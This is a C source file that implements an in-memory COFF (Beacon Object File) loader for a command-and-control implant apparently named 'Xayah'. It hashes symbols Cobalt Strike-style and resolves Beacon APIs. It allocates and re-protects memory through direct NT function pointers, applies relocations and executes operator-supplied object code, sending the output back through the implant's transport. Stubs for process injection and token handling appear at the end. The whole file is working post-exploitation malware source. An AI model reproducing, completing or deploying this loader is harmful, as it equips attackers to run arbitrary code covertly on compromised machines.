#include <Xayah.h>
#include <CoffeeLdr.h>
#include <Syscall.h>
#include <Win32.h>
#include <Hashes.h>
#include <Package.h>
#include <Transport.h>
#include <Tasks.h>
#include <Memory.h>
#include <Debug.h>


/* Win64 */
#if defined(_M_X64) || defined(__x86_64__) || defined(_WIN64)
    #define COFF_PREP_SYMBOL      0xec598a48
    #define COFF_PREP_BEACON      0x353400b0
    #define COFF_PREP_SYMBOL_SIZE 6
    #define COFF_PREP_BEACON_SIZE ( COFF_PREP_SYMBOL_SIZE + 6 )
#endif

#include <stdarg.h>

/* DJB2 (same as CobaltStrike / Jhin CoffeeLdr). NOT Xayah HashStringA. */
static XAYAH ULONG CoffHash( LPVOID String, UINT_PTR Length )
{
    ULONG  Hash = 5381;
    PUCHAR Ptr  = (PUCHAR)String;

    do {
        UCHAR character = *Ptr;

        if ( ! Length ) {
            if ( !*Ptr ) break;
        } else {
            if ( (ULONG)( Ptr - (PUCHAR)String ) >= Length ) break;
            if ( !*Ptr ) ++Ptr;
        }

        if ( character >= 'a' )
            character -= 0x20;

        Hash = ( ( Hash << 5 ) + Hash ) + character;
        ++Ptr;
    } while ( TRUE );

    return Hash;
}

XAYAH VOID CoffeeSymbolNotFound(
    IN PCHAR Symbol
);

XAYAH BOOL CoffeeProcessSections(
    IN PCOFFEE Coffee
);

XAYAH BOOL CoffeeCleanup(
    IN PCOFFEE Coffee
);

XAYAH BOOL CoffeeExecuteFunction(
    IN PCOFFEE Coffee,
    IN PCHAR   Function,
    IN PVOID   Argument,
    IN SIZE_T  Size
);

XAYAH DWORD CoffeeLdr(
    IN PCHAR  EntryName,
    IN PVOID  CoffeeData,
    IN SIZE_T CoffeeSize,
    IN PVOID  ArgData,
    IN SIZE_T ArgSize
) {
    NAMESPACE_XAYAH

    COFFEE   Coffee   = { 0 };
    PVOID    SecPtr   = NULL;
    SIZE_T   SecSze   = 0;
    DWORD    Status   = 0;
    NTSTATUS NtStatus = STATUS_SUCCESS;
    DWORD    SecCnt   = 0;

    if ( ! CoffeeData || CoffeeSize < sizeof(COFF_FILE_HEADER) ) {
        TransmitOutput( XAYAH_CB_ERROR, "coff: empty/short", 17 );
        return 1;
    }

    Coffee.Data     = CoffeeData;
    Coffee.DataSize = CoffeeSize;
    Coffee.Header   = (PCOFF_FILE_HEADER)Coffee.Data;

    if ( Coffee.Header->Machine != MACHINETYPE_AMD64 ) {
        TransmitOutput( XAYAH_CB_ERROR, "coff: bad machine", 17 );
        return 1;
    }
    if ( Coffee.Header->NumberOfSections == 0 || Coffee.Header->NumberOfSections > 96 ) {
        TransmitOutput( XAYAH_CB_ERROR, "coff: bad sections", 18 );
        return 1;
    }
    if ( Coffee.Header->PointerToSymbolTable == 0 ||
         Coffee.Header->PointerToSymbolTable >= CoffeeSize ||
         Coffee.Header->NumberOfSymbols == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "coff: bad symtab", 16 );
        return 1;
    }

    Coffee.Memory.Length += Coffee.Header->NumberOfSections * sizeof( SECTION_MAP );
    Coffee.Memory.Length += 2048;

    for ( SecCnt = 0 ; SecCnt < Coffee.Header->NumberOfSections; SecCnt++ )
    {
        Coffee.Section = C_PTR( U_PTR( Coffee.Data ) + sizeof( COFF_FILE_HEADER ) + U_PTR( sizeof( COFF_SECTION ) * SecCnt ) );
        Coffee.Memory.Length += Coffee.Section->SizeOfRawData + 0x1000;
    }

    {
        FN_NtAllocateVirtualMemory pAlloc =
            (FN_NtAllocateVirtualMemory)Instance->Win32.NtAllocateDirect;
        if ( ! pAlloc )
            pAlloc = (FN_NtAllocateVirtualMemory)LdrFunction(
                Instance->Modules.Ntdll, HASH_NTALLOCATEVIRTUALMEMORY );

        if ( ! pAlloc ||
             ! NT_SUCCESS( NtStatus = pAlloc(
                    NtCurrentProcess(), &Coffee.Memory.Original, 0,
                    &Coffee.Memory.Length,
                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE ) ) )
        {
            TransmitOutput( XAYAH_CB_ERROR, "coff: alloc failed", 18 );
            return 1;
        }
    }

    Coffee.Memory.Buffer = Coffee.Memory.Original;
    Coffee.SecMap        = (PSECTION_MAP)Coffee.Memory.Buffer;
    Coffee.Memory.Buffer = C_PTR( U_PTR( Coffee.Memory.Buffer ) + Coffee.Header->NumberOfSections * sizeof( SECTION_MAP ) );
    Coffee.FunMap        = (PCHAR)Coffee.Memory.Buffer;
    Coffee.Memory.Buffer = C_PTR( U_PTR( Coffee.Memory.Buffer ) + 2048 );

    for ( SecCnt = 0 ; SecCnt < Coffee.Header->NumberOfSections; SecCnt++ )
    {
        Coffee.Section = C_PTR( U_PTR( Coffee.Data ) + sizeof( COFF_FILE_HEADER ) + U_PTR( sizeof( COFF_SECTION ) * SecCnt ) );

        SecPtr               = Coffee.Memory.Buffer;
        SecSze               = Coffee.Section->SizeOfRawData + 0x1000;
        Coffee.Memory.Buffer = C_PTR( U_PTR( Coffee.Memory.Buffer ) + SecSze );

        Coffee.SecMap[ SecCnt ].Original = SecPtr;
        Coffee.SecMap[ SecCnt ].Ptr      = (PCHAR)SecPtr;
        Coffee.SecMap[ SecCnt ].Size     = Coffee.Section->SizeOfRawData;

        if ( Coffee.Section->SizeOfRawData &&
             Coffee.Section->PointerToRawData &&
             (SIZE_T)Coffee.Section->PointerToRawData + Coffee.Section->SizeOfRawData <= Coffee.DataSize )
        {
            MemCopy( Coffee.SecMap[ SecCnt ].Ptr,
                     C_PTR( U_PTR( Coffee.Data ) + Coffee.Section->PointerToRawData ),
                     Coffee.Section->SizeOfRawData );
        }
    }

    Coffee.Symbol = C_PTR( U_PTR( Coffee.Data ) + Coffee.Header->PointerToSymbolTable );
    if ( ! CoffeeProcessSections( &Coffee ) )
    {
        TransmitOutput( XAYAH_CB_ERROR, "coff: reloc failed", 18 );
        Status = 1;
        goto CLEANUP;
    }

    if ( ! CoffeeExecuteFunction( &Coffee, EntryName, ArgData, ArgSize ) )
    {
        TransmitOutput( XAYAH_CB_ERROR, "coff: entry failed", 18 );
        Status = 1;
        goto CLEANUP;
    }

CLEANUP:
    CoffeeCleanup( &Coffee );
    return Status;
}

XAYAH VOID CoffeeSymbolNotFound(
    IN PCHAR Symbol
) {
    TransmitOutput( XAYAH_CB_ERROR, Symbol, (INT)StringLengthA( Symbol ) );
}

XAYAH PVOID CoffeeProcessSymbol(
    IN LPSTR Symbol
) {
    NAMESPACE_XAYAH

    CHAR        Bak[ 1024 ] = { 0 };
    PVOID       FuncAddr    = NULL;
    PCHAR       SymLibrary  = NULL;
    PCHAR       SymFunction = NULL;
    HMODULE     hLibrary    = NULL;
    DWORD       SymHash     = CoffHash( Symbol + COFF_PREP_SYMBOL_SIZE, 0 );
    DWORD       SymBeacon   = CoffHash( Symbol, COFF_PREP_BEACON_SIZE );
    ANSI_STRING AnsiString  = { 0 };

    MemCopy( Bak, Symbol, StringLengthA( Symbol ) + 1 );

    if ( SymBeacon == COFF_PREP_BEACON         || // check if this is a Beacon api
         SymHash   == COFFAPI_TOWIDECHAR       ||
         SymHash   == COFFAPI_GETPROCADDRESS   ||
         SymHash   == COFFAPI_LOADLIBRARYA     ||
         SymHash   == COFFAPI_GETMODULEHANDLE  ||
         SymHash   == COFFAPI_FREELIBRARY      )
    {

        SymFunction = Symbol + COFF_PREP_SYMBOL_SIZE;

        switch ( CoffHash( SymFunction, 0 ) )
        {
            case COFFAPI_BEACONDATAPARSER:

                return SYMBOL( BeaconDataParse );

            case COFFAPI_BEACONDATAINT:

                return SYMBOL( BeaconDataInt );

            case COFFAPI_BEACONDATASHORT:

                return SYMBOL( BeaconDataShort );

            case COFFAPI_BEACONDATALENGTH:

                return SYMBOL( BeaconDataLength );

            case COFFAPI_BEACONDATAEXTRACT:

                return SYMBOL( BeaconDataExtract );

            case COFFAPI_BEACONFORMATALLOC:

                return SYMBOL( BeaconFormatAlloc );

            case COFFAPI_BEACONFORMATRESET:

                return SYMBOL( BeaconFormatReset );

            case COFFAPI_BEACONFORMATFREE:

                return SYMBOL( BeaconFormatFree );

            case COFFAPI_BEACONFORMATAPPEND:

                return SYMBOL( BeaconFormatAppend );

            case COFFAPI_BEACONFORMATPRINTF:

                return SYMBOL( BeaconFormatPrintf );

            case COFFAPI_BEACONFORMATTOSTRING:

                return SYMBOL( BeaconFormatToString );

            case COFFAPI_BEACONFORMATINT:

                return SYMBOL( BeaconFormatInt );

            case COFFAPI_BEACONPRINTF:

                return SYMBOL( BeaconPrintf );

            case COFFAPI_BEACONOUTPUT:

                return SYMBOL( BeaconOutput );

            case COFFAPI_BEACONUSETOKEN:

                return SYMBOL( BeaconUseToken );

            case COFFAPI_BEACONREVERTTOKEN:

                return SYMBOL( BeaconRevertToken );

            case COFFAPI_BEACONISADMIN:

                return SYMBOL( ProcessElevated );

            case COFFAPI_BEACONGETSPAWNTO:

                return SYMBOL( BeaconGetSpawnTo );

            case COFFAPI_BEACONSPAWNTEMPORARYPROCESS:

                return SYMBOL( BeaconSpawnTemporaryProcess );

            case COFFAPI_BEACONINJECTPROCESS:

                return SYMBOL( BeaconInjectProcess );

            case COFFAPI_BEACONINJECTTEMPORARYPROCESS:

                return SYMBOL( BeaconInjectTemporaryProcess );

            case COFFAPI_BEACONCLEANUPPROCESS:

                return SYMBOL( BeaconCleanupProcess );

            case COFFAPI_TOWIDECHAR:

                return SYMBOL( toWideChar );

            case COFFAPI_LOADLIBRARYA:
                return Instance->Win32.LoadLibraryA;

            case COFFAPI_GETPROCADDRESS:
                return Instance->Win32.GetProcAddress;

            case COFFAPI_GETMODULEHANDLE:
                return Instance->Win32.GetModuleHandleA;

            case COFFAPI_FREELIBRARY:
                return Instance->Win32.FreeLibrary;
        }

        goto SymbolNotFound;
    }
    else if ( CoffHash( Symbol, COFF_PREP_SYMBOL_SIZE ) == COFF_PREP_SYMBOL )
    {

        SymLibrary  = Bak + COFF_PREP_SYMBOL_SIZE;
        SymLibrary  = StringTokenA( SymLibrary, STRING( "$" ) );
        SymFunction = SymLibrary + StringLengthA( SymLibrary ) + 1;

        /* BOFs use "KERNEL32$HeapAlloc" → load "KERNEL32.dll" */
        {
            CHAR   LibName[ 72 ];
            UINT32 i = 0;
            BOOL   hasDot = FALSE;

            while ( SymLibrary[ i ] && i < 64 ) {
                if ( SymLibrary[ i ] == '.' ) hasDot = TRUE;
                LibName[ i ] = SymLibrary[ i ];
                i++;
            }
            LibName[ i ] = 0;

            if ( ! hasDot && i + 4 < 71 ) {
                LibName[ i++ ] = '.';
                LibName[ i++ ] = 'd';
                LibName[ i++ ] = 'l';
                LibName[ i++ ] = 'l';
                LibName[ i ] = 0;
            }

            hLibrary = LdrModuleLoad( LibName );
        }

        if ( ! hLibrary )
        {
            goto SymbolNotFound;
        }

        AnsiString.Length        = StringLengthA( SymFunction );
        AnsiString.MaximumLength = AnsiString.Length + sizeof( CHAR );
        AnsiString.Buffer        = SymFunction;

        if ( ! NT_SUCCESS( Instance->Win32.LdrGetProcedureAddress( hLibrary, &AnsiString, 0, &FuncAddr ) ) )
        {

            goto SymbolNotFound;
        }
    }
    else
    {

        goto SymbolNotFound;
    }

    return FuncAddr;

SymbolNotFound:
    CoffeeSymbolNotFound( Symbol );

    return FuncAddr;
}

XAYAH BOOL CoffeeExecuteFunction(
    IN PCOFFEE Coffee,
    IN PCHAR   Function,
    IN PVOID   Argument,
    IN SIZE_T  Size
) {
    NAMESPACE_XAYAH

    PVOID  CoffeeMain = NULL;
    ULONG  OldProtect = 0;
    BOOL   Success    = FALSE;
    DWORD  SymCounter = 0;
    PCHAR  SymName    = NULL;
    PCHAR  StringTable = NULL;

    StringTable = (PCHAR)( Coffee->Symbol + Coffee->Header->NumberOfSymbols );

    while ( SymCounter < Coffee->Header->NumberOfSymbols )
    {
        PCOFF_SYMBOL Sym = &Coffee->Symbol[ SymCounter ];

        if ( Sym->First.Name[ 0 ] != 0 )
            SymName = Sym->First.Name;
        else
            SymName = StringTable + Sym->First.Value[ 1 ];

        if ( SymName && StringCompareA( SymName, Function ) == 0 &&
             Sym->SectionNumber > 0 &&
             (DWORD)( Sym->SectionNumber - 1 ) < Coffee->Header->NumberOfSections )
        {
            SIZE_T ProtSize = Coffee->SecMap[ Sym->SectionNumber - 1 ].Size;
            PVOID  ProtBase = Coffee->SecMap[ Sym->SectionNumber - 1 ].Original;

            if ( ProtSize < 0x1000 ) ProtSize = 0x1000;

            Success = TRUE;

            {
                FN_NtProtectVirtualMemory pProt =
                    (FN_NtProtectVirtualMemory)Instance->Win32.NtProtectDirect;
                if ( ! pProt )
                    pProt = (FN_NtProtectVirtualMemory)LdrFunction(
                        Instance->Modules.Ntdll, HASH_NTPROTECTVIRTUALMEM );

                if ( pProt && NT_SUCCESS( pProt(
                        NtCurrentProcess(), &ProtBase, &ProtSize,
                        PAGE_EXECUTE_READ, &OldProtect ) ) )
                {
                    CoffeeMain = (PVOID)( (PBYTE)Coffee->SecMap[ Sym->SectionNumber - 1 ].Original + Sym->Value );
                    ( ( VOID ( * ) ( PCHAR , ULONG ) ) CoffeeMain )( Argument, (ULONG)Size );
                }
                else
                {
                    TransmitOutput( XAYAH_CB_ERROR, "coff: protect failed", 20 );
                    return FALSE;
                }
            }
            break;
        }

        SymCounter += 1 + Sym->NumberOfAuxSymbols;
    }

    if ( ! Success )
        CoffeeSymbolNotFound( Function );

    return Success;
}

XAYAH BOOL CoffeeCleanup(
    IN PCOFFEE Coffee
) {
    NAMESPACE_XAYAH

    ULONG  OldProtect = 0;
    SIZE_T Sz         = Coffee->Memory.Length;
    PVOID  Base       = Coffee->Memory.Original;

    if ( ! Base )
        return TRUE;

    {
        FN_NtProtectVirtualMemory pProt =
            (FN_NtProtectVirtualMemory)Instance->Win32.NtProtectDirect;
        FN_NtFreeVirtualMemory pFree =
            (FN_NtFreeVirtualMemory)Instance->Win32.NtFreeDirect;

        if ( pProt )
            pProt( NtCurrentProcess(), &Base, &Sz, PAGE_READWRITE, &OldProtect );

        if ( Coffee->Memory.Original && Coffee->Memory.Length )
            MemSet( Coffee->Memory.Original, 0, Coffee->Memory.Length );

        Sz   = 0;
        Base = Coffee->Memory.Original;
        if ( pFree )
            pFree( NtCurrentProcess(), &Base, &Sz, MEM_RELEASE );
    }

    Coffee->Memory.Original = NULL;
    Coffee->Memory.Length   = 0;
    return TRUE;
}

/* Process sections relocation and symbols */
XAYAH BOOL CoffeeProcessSections(
    IN PCOFFEE Coffee
) {
    UINT32 Symbol     = 0;
    PVOID  SymString  = NULL;
    PCHAR  FuncPtr    = NULL;
    DWORD  FuncCount  = 0;
    UINT64 OffsetLong = 0;
    UINT32 Offset     = 0;

    for ( DWORD SectionCnt = 0; SectionCnt < Coffee->Header->NumberOfSections; SectionCnt++ )
    {
        Coffee->Section = C_PTR( U_PTR( Coffee->Data ) + sizeof( COFF_FILE_HEADER ) + U_PTR( sizeof( COFF_SECTION ) * SectionCnt ) );
        Coffee->Reloc   = C_PTR( U_PTR( Coffee->Data ) + Coffee->Section->PointerToRelocations );

        for ( DWORD RelocCnt = 0; RelocCnt < Coffee->Section->NumberOfRelocations; RelocCnt++ )
        {
            if ( Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].First.Name[ 0 ] != 0 )
            {
                Symbol = (UINT32)Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].First.Value[ 1 ];

                if ( Coffee->Reloc->Type == IMAGE_REL_AMD64_ADDR64 )
                {
                    MemCopy( &OffsetLong, Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, sizeof( UINT64 ) );

                    OffsetLong = ( UINT64 ) ( Coffee->SecMap[ Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].SectionNumber - 1 ].Ptr + ( UINT64 ) OffsetLong );

                    MemCopy( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, &OffsetLong, sizeof( UINT64 ) );
                }
                else if ( Coffee->Reloc->Type == IMAGE_REL_AMD64_ADDR32NB )
                {
                    MemCopy( &Offset, Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, sizeof( UINT32 ) );

                    Offset = ( UINT32 ) ( ( PCHAR ) ( Coffee->SecMap[ Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].SectionNumber - 1 ].Ptr + Offset ) - ( PCHAR ) ( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress + 4 ) );

                    MemCopy( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, &Offset, sizeof( UINT32 ) );
                }
                else if ( Coffee->Reloc->Type == IMAGE_REL_AMD64_REL32 )
                {
                    MemCopy( &Offset, Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, sizeof( UINT32 ) );

                    /* UINT32 cast truncates correctly for negative REL32 deltas */
                    Offset += ( UINT32 ) ( Coffee->SecMap[ Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].SectionNumber - 1 ].Ptr - ( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress + 4 ) );

                    MemCopy( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, &Offset, sizeof( UINT32 ) );
                }
                else
                {

                }

            }
            else
            {
                if ( Coffee->Reloc->SymbolTableIndex >= Coffee->Header->NumberOfSymbols ) {
                    TransmitOutput( XAYAH_CB_ERROR, "coff: bad reloc idx", 19 );
                    return FALSE;
                }

                Symbol    = Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].First.Value[ 1 ];
                SymString = ( ( PCHAR ) ( Coffee->Symbol + Coffee->Header->NumberOfSymbols ) ) + Symbol;
                FuncPtr   = CoffeeProcessSymbol( SymString );

                if ( ! FuncPtr )
                {

                    return FALSE;
                }

                if ( Coffee->Reloc->Type == IMAGE_REL_AMD64_REL32 && FuncPtr != NULL )
                {
                    /* FunMap sits BEFORE .text → delta is negative; UINT32 cast is fine.
                     * The old "> 0xffffffff" check treated negative deltas as failure. */
                    MemCopy( Coffee->FunMap + ( FuncCount * sizeof( UINT64 ) ), &FuncPtr, sizeof( UINT64 ) );

                    Offset = ( UINT32 ) ( ( Coffee->FunMap + ( FuncCount * sizeof( UINT64 ) ) ) - ( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress + 4 ) );
                    MemCopy( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, &Offset, sizeof( UINT32 ) );

                    FuncCount++;
                }
                else if ( Coffee->Reloc->Type == IMAGE_REL_AMD64_REL32 )
                {
                    MemCopy( &Offset, Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, sizeof( UINT32 ) );

                    Offset += ( UINT32 ) ( Coffee->SecMap[ Coffee->Symbol[ Coffee->Reloc->SymbolTableIndex ].SectionNumber - 1 ].Ptr - ( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress + 4 ) );

                    MemCopy( Coffee->SecMap[ SectionCnt ].Ptr + Coffee->Reloc->VirtualAddress, &Offset, sizeof( UINT32 ) );
                }
                else
                {

                }

            }

            Coffee->Reloc = C_PTR( U_PTR( Coffee->Reloc ) + sizeof( COFF_RELOC ) );
        }
    }

    return TRUE;
}

XAYAH UINT32 swap_endianess(
    IN UINT32 Int32
) {
    UINT32 TestInt = 0xaabbccdd;
    UINT32 OutInt  = Int32;

    if ( ( ( PUCHAR ) &TestInt )[ 0 ] == 0xdd )
    {
        ( ( PUCHAR ) &OutInt )[ 0 ] = ( ( PUCHAR ) &Int32 )[ 3 ];
        ( ( PUCHAR ) &OutInt )[ 1 ] = ( ( PUCHAR ) &Int32 )[ 2 ];
        ( ( PUCHAR ) &OutInt )[ 2 ] = ( ( PUCHAR ) &Int32 )[ 1 ];
        ( ( PUCHAR ) &OutInt )[ 3 ] = ( ( PUCHAR ) &Int32 )[ 0 ];
    }

    return OutInt;
}

XAYAH VOID BeaconDataParse(
    IN PDATA parser,
    IN PCHAR buffer,
    IN INT   size
) {
    if ( parser == NULL )
        return;

    parser->original = buffer;
    parser->buffer   = buffer;
    parser->length   = size - 4;
    parser->size     = size - 4;
    parser->buffer   += 4;
}

XAYAH INT BeaconDataInt(
    IN PDATA parser
) {
    UINT32 Value = 0;

    if ( parser->length < 4 )
        return 0;

    MemCopy( &Value, parser->buffer, 4 );

    parser->buffer += 4;
    parser->length -= 4;

    return ( INT ) Value;
}

XAYAH SHORT BeaconDataShort(
    IN datap* parser
) {
    UINT16 Value = 0;

    if ( parser->length < 2 )
        return 0;

    MemCopy( &Value, parser->buffer, 2 );

    parser->buffer += 2;
    parser->length -= 2;

    return ( short ) Value;
}

XAYAH INT BeaconDataLength(
    IN PDATA parser
) {
    return parser->length;
}

XAYAH PCHAR BeaconDataExtract(
    IN PDATA parser,
    IN PINT  size
) {
    INT   Length = 0;
    PVOID Data   = NULL;

    if ( parser->length < 4 )
        return NULL;

    MemCopy( &Length, parser->buffer, 4 );

    parser->buffer += 4;

    Data = parser->buffer;
    if ( Data == NULL )
        return NULL;

    parser->length -= 4;
    parser->length -= Length;
    parser->buffer += Length;

    if ( size != NULL )
        *size = Length;

    return Data;
}

/* Map Beacon callback types onto Xayah console types */
static XAYAH INT MapBeaconCb( INT Type )
{
    if ( Type == CALLBACK_ERROR || Type == CALLBACK_MSG_ERRO )
        return XAYAH_CB_ERROR;
    if ( Type == CALLBACK_MSG_GOOD )
        return XAYAH_CB_GOOD;
    return XAYAH_CB_INFO;
}

XAYAH VOID BeaconPrintf(
    IN INT   Type,
    IN PCHAR fmt,
    ...
) {
    NAMESPACE_XAYAH

    va_list VaListArg;
    PVOID   CallbackOutput = NULL;
    INT     CallbackSize   = 0;

    if ( ! fmt ) return;

    if ( ! Instance->Win32.vsnprintf ) {
        TransmitOutput( MapBeaconCb( Type ), fmt, (INT)StringLengthA( fmt ) );
        return;
    }

    va_start( VaListArg, fmt );
    CallbackSize = Instance->Win32.vsnprintf( NULL, 0, fmt, VaListArg );
    va_end( VaListArg );

    if ( CallbackSize <= 0 ) return;

    CallbackOutput = NtHeapAlloc( (SIZE_T)CallbackSize + 1 );
    if ( ! CallbackOutput ) return;

    va_start( VaListArg, fmt );
    Instance->Win32.vsnprintf( CallbackOutput, CallbackSize + 1, fmt, VaListArg );
    va_end( VaListArg );

    TransmitOutput( MapBeaconCb( Type ), (PCHAR)CallbackOutput, CallbackSize );
    MemSet( CallbackOutput, 0, (SIZE_T)CallbackSize + 1 );
    NtHeapFree( CallbackOutput );
}

XAYAH VOID BeaconOutput(
    IN INT   Type,
    IN PCHAR data,
    IN INT   len
) {
    if ( ! data || len <= 0 ) return;
    TransmitOutput( MapBeaconCb( Type ), data, len );
}

XAYAH VOID BeaconFormatAlloc(
    IN OUT PFORMAT format,
    IN     int     MaxSize
) {
    NAMESPACE_XAYAH

    if ( format == NULL )
        return;

    format->original = NtHeapAlloc( MaxSize );
    format->buffer   = format->original;
    format->length   = 0;
    format->size     = MaxSize;
}

XAYAH VOID BeaconFormatReset(
    IN PFORMAT format
) {
    MemSet( format->original, 0, format->size );

    format->buffer = format->original;
    format->length = format->size;
}

XAYAH VOID BeaconFormatFree(
    IN PFORMAT format
) {
    NAMESPACE_XAYAH

    if ( format == NULL )
        return;

    if ( format->original )
    {
        NtHeapFree( format->original );
        format->original = NULL;
    }

    format->buffer = NULL;
    format->length = 0;
    format->size   = 0;
}

XAYAH VOID BeaconFormatAppend(
    IN PFORMAT format,
    IN char*   text,
    IN int     len
) {
    MemCopy( format->buffer, text, len );
    format->buffer += len;
    format->length += len;
}

XAYAH VOID BeaconFormatPrintf(
    IN PFORMAT format,
    IN char* fmt,
    ...
) {
    NAMESPACE_XAYAH

    va_list args   = { 0 };
    int     length = 0;

    if ( ! format || ! fmt || ! Instance->Win32.vsnprintf )
        return;

    va_start( args, fmt );
    length = Instance->Win32.vsnprintf( NULL, 0, fmt, args );
    va_end( args );

    if ( length <= 0 ) return;
    if ( format->length + length > format->size )
        return;

    va_start( args, fmt );
    Instance->Win32.vsnprintf( format->buffer, length + 1, fmt, args );
    va_end( args );

    format->length += length;
    format->buffer += length;
}

XAYAH char* BeaconFormatToString(
    IN  PFORMAT format,
    OUT int*    size
) {
    *size = format->length;
    return format->original;
}

XAYAH VOID BeaconFormatInt(
    IN PFORMAT format,
    IN int     value
) {
    UINT32 Int32 = value;
    UINT32 Data  = 0;

    if ( format->length + 4 > format->size )
        return;

    Data = swap_endianess( Int32 );
    MemCopy( format->buffer, &Data, 4 );

    format->length += 4;
    format->buffer += 4;
}

XAYAH BOOL BeaconUseToken(
    IN HANDLE token
) {
    // TODO: handle this
    return TRUE;
}

XAYAH VOID BeaconRevertToken(
    IN VOID
) {
    // TODO: handle this
}

XAYAH VOID BeaconGetSpawnTo(
    IN  BOOL  x86,
    OUT char* buffer,
    IN  int   length
) {
    // TODO: handle this
}

XAYAH BOOL BeaconSpawnTemporaryProcess(
    IN  BOOL                 x86,
    IN  BOOL                 ignoreToken,
    OUT STARTUPINFO*         sInfo,
    OUT PROCESS_INFORMATION* pInfo
) {
    return FALSE;
}

XAYAH VOID BeaconInjectProcess(
    IN HANDLE hProc,
    IN int    pid,
    IN char*  payload,
    IN int    p_len,
    IN int    p_offset,
    IN char*  arg,
    IN int    a_len
) {
    // TODO: handle this
}

XAYAH VOID BeaconInjectTemporaryProcess(
    OUT PROCESS_INFORMATION* pInfo,
    IN  char*                payload,
    IN  int                  p_len,
    IN  int                  p_offset,
    IN  char*                arg,
    IN  int                  a_len
) {
    // TODO: handle this
}

XAYAH VOID BeaconCleanupProcess(
    IN PROCESS_INFORMATION* pInfo
) {
    // TODO: handle this
}

XAYAH BOOL toWideChar(
    IN  char*    src,
    OUT wchar_t* dst,
    IN  int      max
) {
    // TODO: handle this
    return FALSE;
}